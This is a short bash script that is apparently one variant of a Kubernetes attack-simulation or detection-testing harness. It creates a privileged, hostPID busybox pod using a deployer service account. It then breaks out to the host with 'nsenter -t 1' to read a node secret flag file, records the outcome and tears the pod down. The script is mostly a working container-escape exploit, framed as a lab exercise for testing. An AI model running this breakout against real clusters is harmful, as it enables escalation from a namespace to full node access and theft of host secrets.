#!/usr/bin/env bash
# S2 / variant C: privileged + hostPID pod, read via the classic `nsenter -t 1`
# breakout instead of /proc/1/root. Same footprint as A, different technique.
# NOTE: uses busybox's nsenter applet. If it misbehaves, use variant A instead.
SCENARIO="s2-privileged-pod"; VARIANT="c"; NS="ops"; SA="deployer"
source "$(dirname "${BASH_SOURCE[0]}")/../lib.sh"
RUN_ID="${SCENARIO}-${VARIANT}-$(rid)"
POD="pwn-${VARIANT}-$(rid | tr '[:upper:]' '[:lower:]')"
make_kubeconfig "$NS" "$SA"

START=$(ts); echo "[$RUN_ID] start"
cat <<EOF | k apply -f - >/dev/null 2>&1 || true
apiVersion: v1
kind: Pod
metadata:
  name: $POD
  namespace: $NS
spec:
  hostPID: true
  restartPolicy: Never
  containers:
  - name: c
    image: busybox:1.36
    command: ["sleep", "3600"]
    securityContext:
      privileged: true
EOF
for _ in $(seq 30); do [[ "$(k get pod "$POD" -o jsonpath='{.status.phase}' 2>/dev/null || true)" == Running ]] && break; sleep 2; done
FLAG=$(kexec "$POD" -- nsenter -t 1 -m -u -i -n -p -- cat /node-secret-s2.txt 2>/dev/null || true)
END=$(ts)

[[ "$FLAG" == FLAG-* ]] && G=yes || G=no
echo "[$RUN_ID] end goal=$G recovered='$FLAG'"
record_run "$G"
k delete pod "$POD" --wait=false --ignore-not-found >/dev/null 2>&1 || true   # teardown, outside the run window
